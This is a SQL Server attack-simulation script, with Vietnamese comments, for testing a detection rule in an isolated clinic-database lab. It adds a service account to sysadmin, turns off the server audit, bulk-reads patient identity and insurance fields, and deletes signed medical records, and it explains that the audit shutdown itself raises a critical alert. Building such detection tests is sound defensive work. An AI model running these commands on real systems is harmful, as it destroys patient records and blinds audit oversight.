-- variant_disable_audit_first.sql  (BIEN THE SC3, chi dung o lan thu danh gia)
-- Kich ban 3 theo THU TU KHAC: tat audit TRUOC roi moi doc/xoa benh an.
-- Lab co lap. MITRE: T1562.001 (truoc), T1005/T1485 (sau).
--
-- VI SAO QUAN TRONG (tra loi cau "tan cong doi thu tu/dien bien khac thi sao", ghi vao quyen 5.4/5.6):
--   Ke tan cong co the tat audit NGAY DAU de "bit mat" truoc khi pha hoai. Bien the nay chung minh:
--   chinh lenh TAT AUDIT da sinh 33205 STATE=OFF -> SC3-V4 bat CRITICAL ngay, khong co whitelist cho ai.
--   Vay tat audit truoc KHONG tao diem mu: no kich hoat canh bao nghiem trong nhat. Sau khi audit OFF,
--   cac buoc DELETE/doc KHONG con sinh 33205 (dung nhu ke tan cong muon) - nhung da bi phat hien o buoc tat.
--   Day la ly do SC3-V4 chot chan nhom pha hoai (doi role, tat audit, DELETE/DROP/TRUNCATE) KHONG whitelist.
--
-- BAT BUOC: bien the chi chay o lan thu de DANH GIA, KHONG dung luc tune. Tien de: da o quyen sysadmin (P2).
-- Thu tu: P2 (len sysadmin) -> file nay (tat audit TRUOC) -> doc/xoa (se KHONG con 33205).

SELECT SYSUTCDATETIME() AS VARIANT_BatDau;
GO

-- P2 (persistence): len sysadmin de du quyen tat audit + bypass DENY DELETE.
ALTER SERVER ROLE [sysadmin] ADD MEMBER [CLINIC\SVC_HIS_Database];
GO

-- B1: TAT AUDIT TRUOC (anti-forensics som). Chinh lenh nay sinh 33205 STATE=OFF -> SC3-V4 CRITICAL.
USE master;
GO
ALTER SERVER AUDIT [Audit_BaoVeDuLieuBenhAn_TT13] WITH (STATE = OFF);
GO

-- B2: doc hang loat + xoa benh an da ky. Luc nay audit da OFF nen KHONG sinh 33205 (dung y do tan cong).
--     Nhung hanh vi tat audit o B1 da bi bat. Day la bang chung chot chan khong whitelist cua V4.
SELECT MaBenhAn, SoCCCD, MaTheBHYT, HoTen FROM HIS_ClinicDB.dbo.HoSoBenhAn;
GO
DELETE FROM HIS_ClinicDB.dbo.HoSoBenhAn WHERE DaKySoTT13 = 1;
GO

SELECT SYSUTCDATETIME() AS VARIANT_KetThuc;
GO
